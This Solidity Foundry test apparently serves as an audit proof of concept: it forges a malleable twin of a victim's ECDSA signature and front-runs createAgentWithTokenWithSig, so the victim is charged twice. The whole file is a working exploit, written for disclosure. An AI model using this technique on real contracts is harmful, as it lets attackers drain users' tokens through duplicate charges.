// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9017_L06_r1 is ExhibitHarness {
    address constant ALICE_PK_HOLDER = address(0xBEEF); // placeholder, not used
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(address(this), 1_000_000e18);
        mockToken.mint(address(0xABCD), 1_000_000e18); // spare
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _setupPayment();

        address alice = makeAddr("alice");
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        _victim(alice);
        _protocol(address(blueprint));

        // Alice funds and approves the protocol (normal use for gasless creation)
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);

        // Alice signs intent for createAgentWithTokenWithSig
        uint256 alicePk = 0xA11CE;
        alice = vm.addr(alicePk);
        _victim(alice);
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("project-A");
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(alicePk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Malleable twin: (r, n - s, v flipped)
        bytes32 s2 = bytes32(N - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        bytes memory sigTwin = abi.encodePacked(r, s2, v2);

        // sanity: twin recovers alice on vulnerable code
        address rec = blueprint.getSignerAddress(digest, sigTwin);
        assertTrue(rec == alice, "twin does not recover alice (OZ rejects high-s)");

        address attacker = makeAddr("mev");
        _attacker(attacker);

        // Attacker front-runs with the twin signature
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sigTwin);

        // Alice's original transaction lands afterwards and also succeeds
        vm.prank(alice);
        blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig);

        // Alice was charged twice for one signed intent
        uint256 charged = 1000e18 - mockToken.balanceOf(alice);
        assertEq(charged, 200e18, "expected double charge");
        assertEq(mockToken.balanceOf(feeWallet), 200e18, "fee wallet got 2x cost");
    }
}
